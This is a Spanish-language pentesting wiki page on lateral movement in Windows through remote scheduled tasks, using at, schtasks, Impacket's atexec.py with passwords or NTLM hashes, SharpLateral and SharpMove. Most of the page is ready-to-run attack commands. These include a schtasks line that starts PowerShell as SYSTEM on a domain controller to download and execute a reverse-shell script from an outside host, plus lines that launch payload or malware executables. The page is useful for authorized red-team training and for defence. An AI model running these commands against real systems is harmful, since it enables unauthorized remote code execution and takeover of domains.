# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Cómo funciona

Con acceso administrativo a un host Windows, un operador puede crear e iniciar una tarea programada de forma remota. La opción `/S` selecciona el host remoto; `/U` y `/P` proporcionan credenciales para crear la tarea cuando sea necesario, y `/RU` selecciona la cuenta con la que se ejecuta la tarea. El comando indicado por `/TR` debe existir en el sistema remoto.<sup>[[1]](#references)</sup>

El comando antiguo `at` también puede programar un comando en un host remoto cuando el servicio Schedule está en ejecución. Ejecuta los trabajos programados con la cuenta de servicio, que suele ser `SYSTEM`:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Crea la tarea y luego iníciala:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Por ejemplo:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Para una tarea semanal recurrente, usa una programación semanal válida y especifica el día explícitamente:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Una acción de tarea también puede invocar PowerShell directamente. El siguiente ejemplo de laboratorio descarga y ejecuta un script; aloja la carga útil únicamente en una infraestructura autorizada para la evaluación:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

`atexec.py` de Impacket automatiza la ejecución remota de comandos mediante el servicio Programador de tareas y admite autenticación con contraseña, hash NTLM o Kerberos.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` mediante SMB

Ejecuta comandos mediante el Programador de tareas (usando _\pipe\atsvc_ a través de SMB).\
En **kali** , se encuentra en /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral y SharpMove

SharpLateral proporciona un método de ejecución mediante tareas programadas:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove proporciona otra implementación del Programador de tareas:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Más información sobre el [**uso de schtasks con tickets plateados aquí**](../active-directory-methodology/silver-ticket.md#host).

Elimina las tareas de prueba después de usarlas:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Microsoft Learn - crear schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - comando `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
